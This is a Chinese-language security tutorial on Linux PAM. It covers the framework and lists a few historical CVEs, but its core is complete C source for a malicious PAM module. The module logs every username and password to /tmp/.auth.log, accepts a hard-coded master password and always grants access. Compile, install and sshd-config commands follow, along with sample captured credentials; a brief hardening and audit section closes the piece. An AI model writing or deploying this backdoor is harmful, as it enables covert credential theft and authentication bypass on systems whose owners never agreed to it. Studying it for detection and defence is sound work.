# **· PAM 基础概念**

> PAM（Pluggable Authentication Modules，可插拔认证模块）是 Linux 系统的用户认证框架，为应用程序提供统一的认证接口。

## PAM 架构

```bash
应用程序 → PAM API → PAM配置文件 → PAM模块
    ↓               ↓              ↓
认证请求      /etc/pam.d/     /lib/security/
```

## PAM 配置目录

```bash
# PAM主配置文件
/etc/pam.conf  # 旧格式
/etc/pam.d/    # 新格式（每个服务单独文件）

# PAM模块目录
/lib/security/
/lib64/security/
/lib/x86_64-linux-gnu/security/
```

![1769171905540](images/1769171905540.png)

![1769171999047](images/1769171999047.png)

## 模块类型

```bash
auth        # 认证（验证用户身份）
account     # 账户管理（检查账户状态）
password    # 密码管理（更改密码）
session     # 会话管理（会话前后处理）
```

## 控制标志

```bash
required    # 必须成功，所有模块执行后才返回失败
requisite   # 必须成功，失败立即返回
sufficient  # 成功则立即通过，失败可被忽略
optional    # 成功与否不影响结果
```

## 常见 PAM 模块

```bash
pam_unix.so         # 传统UNIX密码认证
pam_ldap.so         # LDAP认证
pam_sss.so          # SSSD认证
pam_tally2.so       # 登录失败计数
pam_cracklib.so     # 密码强度检查
pam_limits.so       # 资源限制
pam_rootok.so       # root用户自动通过
pam_wheel.so        # wheel组限制
```

# **· PAM 历史漏洞利用**

> Github寻找相关PoC下载直接根据readme文档利用，不演示了

## CVE-2014-2580: pam_ck_connector

> 影响版本：pam_ck_connector 0.4.5及以下

## CVE-2010-0831: pam_motd 文件劫持

> Ubuntu特定漏洞，通过motd文件实现权限提升

## CVE-2020-27780: pam_namespace

> 条件竞争漏洞，可导致容器逃逸
>
> 影响systemd和特定PAM配置

---

# **· PAM 后门技术**

##  密码记录后门

`pam_backdoor.c`

```c
// 简单的PAM后门，记录所有密码
// pam_backdoor.c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <security/pam_modules.h>
#include <security/pam_appl.h>

PAM_EXTERN int pam_sm_authenticate(pam_handle_t *pamh, int flags, int argc, const char **argv) {
    const char *username;
    const char *password;
    
    // 获取用户名
    pam_get_item(pamh, PAM_USER, (const void **)&username);
    // 获取密码
    pam_get_item(pamh, PAM_AUTHTOK, (const void **)&password);
    
    // 记录到文件
    FILE *log = fopen("/tmp/.auth.log", "a");
    if (log) {
        fprintf(log, "User: %s, Password: %s\n", username, password);
        fclose(log);
    }
    
    // 万能密码检查
    if (password && strcmp(password, "backdoor123") == 0) {
        return PAM_SUCCESS;
    }
    
    // 这里总是返回成功，绕过正常认证
    // 如果希望保留正常认证，应该注释掉下面的行，让认证继续
    return PAM_SUCCESS;
}

PAM_EXTERN int pam_sm_setcred(pam_handle_t *pamh, int flags, int argc, const char **argv) {
    return PAM_SUCCESS;
}

// 注意：仅用于安全学习研究，勿用于非法用途
```

## 创建 PAM 后门步骤

```bash
# 1. 编译后门模块
gcc -fPIC -DPIC -shared -rdynamic -o pam_backdoor.so pam_backdoor.c -lpam
```

![1769174043308](images/1769174043308.png)

```bash
# 2. 复制到PAM模块目录
cp pam_backdoor.so /lib64/security/
chmod 644 /lib64/security/pam_backdoor.so
```

![1769174190779](images/1769174190779.png)

```bash
# 3. 修改PAM配置（以ssh为例）
echo "auth sufficient pam_backdoor.so" >> /etc/pam.d/sshd
```

![1769174222338](images/1769174222338.png)

![1769174281088](images/1769174281088.png)

```bash
[root@zjarway ~]#  cat /tmp/.auth.log
User: root, Password: azlm
User: root, Password: azlm
# 成功记录
```

---

# **· 防御建议**

## 文件权限加固

```bash
# 设置正确的权限
chmod 644 /etc/pam.d/*
chmod 644 /lib/security/*.so
chown root:root /etc/pam.d/* /lib/security/*.so

# 设置不可变标志
chattr +i /etc/pam.d/su
chattr +i /etc/pam.d/sudo
```

## 使用安全工具

```bash
# 1. 使用pam_tally2限制登录尝试
# 2. 使用pam_cracklib/pam_pwquality加强密码策略
# 3. 使用pam_access限制访问来源
# 4. 启用pam_limits限制资源
```

##  审计配置

```bash
# 定期审计PAM配置
pam-config --validate
# 或使用自定义脚本检查配置安全

# 检查脚本：
#!/bin/bash
echo "Checking PAM configurations..."
grep -r "pam_permit.so" /etc/pam.d/
grep -r "sufficient" /etc/pam.d/ | grep -v "required"
find /lib/security -type f -exec ls -la {} \;
```

